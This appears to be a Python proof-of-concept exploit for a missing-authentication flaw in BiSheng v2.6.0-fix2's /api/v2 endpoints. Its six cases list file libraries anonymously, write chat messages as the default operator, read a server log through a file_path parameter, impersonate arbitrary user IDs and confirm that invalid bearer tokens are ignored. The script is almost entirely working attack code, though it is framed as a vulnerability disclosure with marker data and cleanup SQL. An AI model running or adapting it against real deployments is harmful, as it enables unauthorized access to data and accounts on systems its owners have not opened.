#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# PoC — BiSheng v2.6.0-fix2 missing authentication on /api/v2 executes requests as root (CWE-306, CVSS 9.1)
# Dynamically verified 2026-11-19 against BiSheng v2.6.0-fix2.

import json
import os
import secrets
import sys
import urllib.error
import urllib.parse
import urllib.request

BASE = os.environ.get("BISHENG_BASE", "http://127.0.0.1:7860").rstrip("/")
MARKER = "BISHENG_MARKER_" + secrets.token_hex(4)
FLOW_ID = secrets.token_hex(16)
NOW = "2026-01-01 00:00:00"

def request(method, path, body=None, extra_headers=None):
    data = None if body is None else json.dumps(body).encode()
    req = urllib.request.Request(BASE + path, data=data, method=method)
    req.add_header("Content-Type", "application/json")
    for key, value in (extra_headers or {}).items():
        req.add_header(key, value)
    try:
        with urllib.request.urlopen(req, timeout=60) as response:
            return response.status, response.read()
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read()
    except urllib.error.URLError as exc:
        return -1, repr(exc).encode()

def envelope(raw):
    try:
        parsed = json.loads(raw.decode("utf-8", "replace"))
    except Exception:
        return None, None
    return parsed.get("status_code"), parsed.get("data")

def show(label, status, raw, limit=300):
    code, data = envelope(raw)
    text = raw.decode("utf-8", "replace")
    print("[*] %s: HTTP %s status_code %s" % (label, status, code))
    print("    " + text[:limit].replace("\n", " "))

#Case A: anonymous v2 list
status, raw = request("GET", "/api/v2/filelib/?type=1")
show("A anonymous v2 list", status, raw)

#Case B: v1 control must require authentication
status, raw = request("GET", "/api/v1/user/info")
show("B v1 control", status, raw)

#Case C: anonymous chat message write as the default operator
payload = {
    "flow_id": FLOW_ID,
    "chat_id": MARKER,
    "message_list": [
        {"is_send": False, "message": MARKER, "create_time": NOW, "extra": {}}
    ],
}
status, raw = request("POST", "/api/v2/chat/sync/messages", payload)
show("C anonymous chat write", status, raw)
print("    SQL check: SELECT id,user_id,tenant_id,chat_id,message FROM bisheng.chatmessage WHERE chat_id='%s';" % MARKER)
print("    Cleanup: DELETE FROM bisheng.chatmessage WHERE chat_id='%s';" % MARKER)

#Case D: anonymous application log read
query = urllib.parse.urlencode({"file_path": "/app/data/bisheng.log"})
status, raw = request("GET", "/api/v2/filelib/download_statistic?" + query)
print("[*] D anonymous log read: HTTP %s bytes %s" % (status, len(raw)))
#Log content is intentionally not printed; the byte count proves the read.

#Case E: caller-supplied user_id
for uid in ("1", "999"):
    status, raw = request("GET", "/api/v2/filelib/?type=1&user_id=" + uid)
    show("E anonymous list user_id=%s" % uid, status, raw)

#Case F: v2 ignores an invalid bearer token
status, raw = request("GET", "/api/v2/filelib/?type=1",
                      extra_headers={"Authorization": "Bearer this.is.not.a.valid.token"})
show("F invalid bearer", status, raw)
